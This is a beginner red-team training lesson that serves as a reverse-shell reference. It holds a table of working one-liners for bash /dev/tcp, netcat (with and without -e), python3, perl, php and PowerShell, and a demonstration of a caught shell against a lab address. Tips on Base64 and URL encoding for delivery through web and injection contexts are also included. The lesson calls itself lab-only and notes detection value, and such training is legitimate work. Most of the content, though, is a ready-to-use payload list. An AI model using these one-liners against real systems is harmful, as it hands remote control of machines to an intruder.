---
title: Reverse-Shell Reference
status: draft
level: beginner
time: 45 min
created: 2026-12-20
prerequisites: [03-exploitation/03-reverse-and-bind-shells]
tools: [nc, bash, python3, powershell]
lab-safe: yes
---

# Lesson 10.01 — Reverse-Shell Reference

> After this lesson you have a tested cheat sheet of reverse-shell one-liners for Linux and Windows and know which to try when your first choice is missing.

## 1. Concept

A reverse shell makes the target connect back to your listener (Lesson 03.03). Targets differ in what's installed, so you need several equivalents. This lesson is a *reference* — collect the ones that work in your lab and keep them handy. Always set your listener first (`nc -lvnp 443`) and substitute your `LHOST`/`LPORT`.

Analogy: a ring of spare keys cut for different locks — bash, python, nc, PowerShell — so a missing interpreter never stops you.

New terms (→ `GLOSSARY.md`): **one-liner**, **interpreter availability**, **URL-encoding for web delivery**.

## 2. Why it matters

- **Defender's view:** these exact patterns (`/dev/tcp`, `IEX (New-Object Net.WebClient)`, `nc -e`) are signatured; recognizing them is core detection content.
- **Attacker's view:** when the box has no python but has bash, or no bash but has perl, you need the right variant instantly — fumbling wastes exam time.

## 3. Essential one-liners

Set a listener first: `rlwrap nc -lvnp 443`

| Platform | One-liner |
|---------|--------------|
| Bash | `bash -i >& /dev/tcp/LHOST/443 0>&1` |
| Bash (alt) | `0<&196;exec 196<>/dev/tcp/LHOST/443; sh <&196 >&196 2>&196` |
| nc (with -e) | `nc -e /bin/sh LHOST 443` |
| nc (no -e) | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|/bin/sh -i 2>&1\|nc LHOST 443 >/tmp/f` |
| Python3 | `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("LHOST",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'` |
| Perl | `perl -e 'use Socket;$i="LHOST";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'` |
| PHP | `php -r '$s=fsockopen("LHOST",443);exec("/bin/sh -i <&3 >&3 2>&3");'` |
| PowerShell | `powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('LHOST',443);$s=$c.GetStream();[byte[]]$b=0..65535\|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1\|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()};$c.Close()"` |

(Replace `LHOST`/`443`. For web delivery, URL-encode the one-liner.)

## 4. Demonstration

The two you'll use most:

```bash
# listener
rlwrap nc -lvnp 443
```

```bash
# Linux target
bash -i >& /dev/tcp/192.168.56.1/443 0>&1
```

```text
connect to [192.168.56.1] from (UNKNOWN) [192.168.56.141] 44122
www-data@victim:/$ id
```

```powershell
# Windows target (one line; use a Base64 -enc form if quoting breaks)
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('192.168.56.1',443);..."
```

Then stabilize (Lesson 03.04). What to notice: try bash `/dev/tcp` first on Linux (no extra tools); fall back to python/perl/php by what's installed (`which python3 perl php`). On Windows use the PowerShell client, Base64-encoded (`-enc`) when a web/injection context mangles quotes.

## 5. Hands-on practice

Target: *your lab VMs.*

1. Catch a shell on a Linux box with bash `/dev/tcp`.
2. On the same box, repeat with python3 and with the `mkfifo` nc variant.
3. Check which interpreters exist (`which python3 perl php nc`).
4. Catch a PowerShell reverse shell on a Windows VM.
5. Save the variants that worked, with your LHOST filled in, to `13-tools/`.

## 6. Verification

- [ ] I landed shells via at least three different one-liners.
- [ ] I handled a box that lacked my first-choice interpreter.
- [ ] I caught a PowerShell reverse shell.
- [ ] I saved a personal, tested cheat sheet.

## 7. Check yourself

1. Why keep multiple reverse-shell variants?
2. Which Linux one-liner needs no extra tools, and why?
3. When do you Base64-encode the PowerShell version?
4. What do you do immediately after catching a raw shell?

(Answers at the bottom.)

## 8. Ethics and safety note

Reverse shells are remote control of another machine — lab/authorized targets only, callbacks to your lab IP only. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Keep your tested cheat sheet in `13-tools/`; record which variant each box needed in `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add payloads 10.01 (reverse-shell reference)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| No callback | Wrong LHOST/port blocked | Use lab IP; try 443/53; confirm listener up |
| `nc -e` invalid | OpenBSD netcat | Use `/dev/tcp` or the `mkfifo` variant |
| PowerShell quoting breaks | Web/injection context | Base64 `-enc` the command; URL-encode |
| Shell unusable | Dumb shell | Stabilize (03.04) |

## Further reading

- PayloadsAllTheThings "Reverse Shell Cheat Sheet"; revshells.com; HackTricks shells page.

## Answers

1. Targets have different interpreters installed; you need a variant that matches what's available.
2. The bash `/dev/tcp` one-liner — bash's built-in pseudo-device needs no netcat/python/perl.
3. When quotes/characters get mangled by a web form or injection context, `-enc` with Base64 avoids the issue.
4. Stabilize it into a full interactive TTY (Lesson 03.04) before doing real work.
